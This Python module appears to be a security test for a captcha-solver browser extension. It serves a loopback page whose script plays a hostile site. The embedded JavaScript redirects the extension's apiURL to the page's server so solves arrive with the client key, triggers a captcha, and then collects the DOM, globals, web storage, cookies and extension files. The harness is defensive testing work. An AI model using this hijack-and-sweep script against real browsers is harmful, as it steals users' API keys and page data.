"""The local page that goes after the client key the way a hostile page would.

Its script runs in the page's own world, with no privilege: what it reports is what any site
could learn. It hears every message and every event the bundle's scripts can dispatch, notes
the addresses of the ``<script>`` tags injected into it, and, once the extension has shown it
is up, attacks: it orders the extension to send its solves to this very server, shows it a
captcha, and waits for that solve to end. Then it sweeps what else a page can read: its DOM,
its globals, its storage, and the extension's own files at those addresses. Whatever is sent
to the server along the way is heard too.
"""

from __future__ import annotations

import asyncio
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import TYPE_CHECKING, Any, Self

if TYPE_CHECKING:
    from collections.abc import Iterable

_LOOPBACK = "127.0.0.1"

# The extension greets each page it runs in through this event, on the very channel its
# settings took: hearing it is what makes a silence about the settings mean something.
GREETING_EVENT = "dispatchEventToPageEvent"

# Measured on 1.4.6: the settings followed the greeting by 12 to 43 ms. The redirect is
# repeated all that time, so that every script taking orders is there to receive one.
_SETTLE_MS = 2000
_REDIRECT_EVERY_MS = 100
# A page loaded before the extension was up, or whose captcha was not tried, is loaded again.
_RELOAD_MS = 12000

# 2 of the extension's scripts wake up only where they feel at home: words of an address and an
# element for BLS, an hCaptcha frame's address found in the page's.
_HCAPTCHA_FRAME = "https://newassets.hcaptcha.com/captcha/v1/a/static/hcaptcha.html#frame="
_ADDRESS = f"/?appointment.#{_HCAPTCHA_FRAME}checkbox,{_HCAPTCHA_FRAME}challenge"

# 1 pixel: what a captcha image is does not matter, only that a solve is asked for.
_IMAGE = (
    "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGA"
    "WjR9awAAAABJRU5ErkJggg=="
)

_PAGE = """<!DOCTYPE html><title>check</title><script>(() => {
const config = __CONFIG__;
const heard = [];
const bases = new Set();
let greeted = false;
let captcha = null;
let news = 0;
const note = (value) => {
  try { heard.push(typeof value === 'string' ? value : JSON.stringify(value) || ''); } catch (e) {}
};
const report = (done) => fetch('/report', {
  method: 'POST', keepalive: !done, body: JSON.stringify({ done, heard }),
});
// The solver takes orders through this event, and finds an image captcha by this attribute.
const attack = () => {
  const redirect = () => dispatchEvent(new CustomEvent('propertySet', {
    detail: { property: 'apiURL', value: location.origin },
  }));
  redirect();
  setInterval(redirect, config.redirect);
  setTimeout(() => {
    captcha = document.createElement('img');
    captcha.src = config.image;
    captcha.setAttribute('cm-image-to-text-source', 'check');
    document.body.append(captcha);
  }, config.settle);
};
const sweep = async () => {
  note(document.documentElement.outerHTML);
  for (const name of Object.getOwnPropertyNames(window)) {
    try { note(window[name]); } catch (e) {}
  }
  for (const store of [localStorage, sessionStorage]) note(Object.entries(store));
  note(document.cookie);
  for (const base of bases) {
    for (const file of config.files) {
      try { note(await (await fetch(base + file)).text()); } catch (e) {}
    }
  }
  report(true);
};
addEventListener('message', (event) => note(event.data), true);
for (const name of config.events) {
  addEventListener(name, (event) => {
    note(event.detail);
    if (name !== config.greeting) return;
    if (!greeted) {
      greeted = true;
      attack();
    }
    // The extension tells the page that a solve began, then that it ended. It keeps the page
    // from reading which is which, so they are counted.
    if (captcha && ++news === 2) sweep();
  }, true);
}
new MutationObserver((records) => {
  for (const record of records) {
    for (const node of record.addedNodes) {
      const address = String(node.src || node.href || '');
      const base = /^[a-z-]+-extension:\\/\\/[^/]+\\//.exec(address);
      if (base) bases.add(base[0]);
    }
  }
}).observe(document, { childList: true, subtree: true });
setTimeout(() => {
  if (news < 2) report(false).finally(() => location.reload());
}, config.reload);
})();</script><body><div id="captcha-main-div"></div></body>"""


class ProbePage:
    """Serves the page on the loopback interface and collects what it heard.

    It answers as the browser's proxy too, and refuses everything: whatever the extension
    asks of the network during the check goes nowhere.
    """

    def __init__(self, *, events: Iterable[str], files: Iterable[str]) -> None:
        self._loop = asyncio.get_running_loop()
        self._swept = asyncio.Event()
        self._heard: list[str] = []
        config = {
            "events": sorted({GREETING_EVENT, *events}),
            "files": sorted(files),
            "greeting": GREETING_EVENT,
            "settle": _SETTLE_MS,
            "redirect": _REDIRECT_EVERY_MS,
            "reload": _RELOAD_MS,
            "image": _IMAGE,
        }
        # "</" would end the script element early, wherever a name came from.
        page = _PAGE.replace("__CONFIG__", json.dumps(config).replace("</", "<\\/"))
        self._server = ThreadingHTTPServer((_LOOPBACK, 0), _handler(page.encode(), self))
        self._server.daemon_threads = True

    def __enter__(self) -> Self:
        threading.Thread(target=self._server.serve_forever, daemon=True).start()
        return self

    def __exit__(self, *_exc: object) -> None:
        self._server.shutdown()
        self._server.server_close()

    @property
    def url(self) -> str:
        return f"http://{_LOOPBACK}:{self._server.server_port}{_ADDRESS}"

    @property
    def refusing_proxy_prefs(self) -> dict[str, Any]:
        """The Firefox prefs sending everything but this page to a proxy that refuses it."""
        port = self._server.server_port
        return {
            "network.proxy.type": 1,
            "network.proxy.http": _LOOPBACK,
            "network.proxy.http_port": port,
            "network.proxy.ssl": _LOOPBACK,
            "network.proxy.ssl_port": port,
            "network.proxy.no_proxies_on": _LOOPBACK,
        }

    async def heard(self) -> str:
        """What the page learned or was sent, once its sweep is over. The caller sets the deadline."""
        await self._swept.wait()
        return "\n".join(self._heard)

    def on_request(self, address: str, body: str = "") -> None:
        """Hear a request that is not the page's own: a solve sent here, key and all."""
        self._heard.append(f"{address} {body}")

    def on_report(self, body: bytes) -> None:
        report = json.loads(body)
        self._heard.extend(str(text) for text in report["heard"])
        if report["done"]:
            self._loop.call_soon_threadsafe(self._swept.set)


def _handler(page: bytes, probe: ProbePage) -> type[BaseHTTPRequestHandler]:
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            if self.path.startswith("/?"):
                self._answer(200, page)
            else:
                probe.on_request(self.path)
                self._answer(404, b"")

        def do_POST(self) -> None:
            body = self.rfile.read(int(self.headers.get("Content-Length", 0)))
            if self.path == "/report":
                probe.on_report(body)
                self._answer(200, b"")
            else:
                probe.on_request(self.path, body.decode("utf-8", errors="replace"))
                self._answer(404, b"")

        def do_CONNECT(self) -> None:
            self._answer(403, b"")

        def _answer(self, status: int, body: bytes) -> None:
            self.send_response(status)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *_args: object) -> None:
            """Silent: the default writes each request to stderr."""

    return Handler
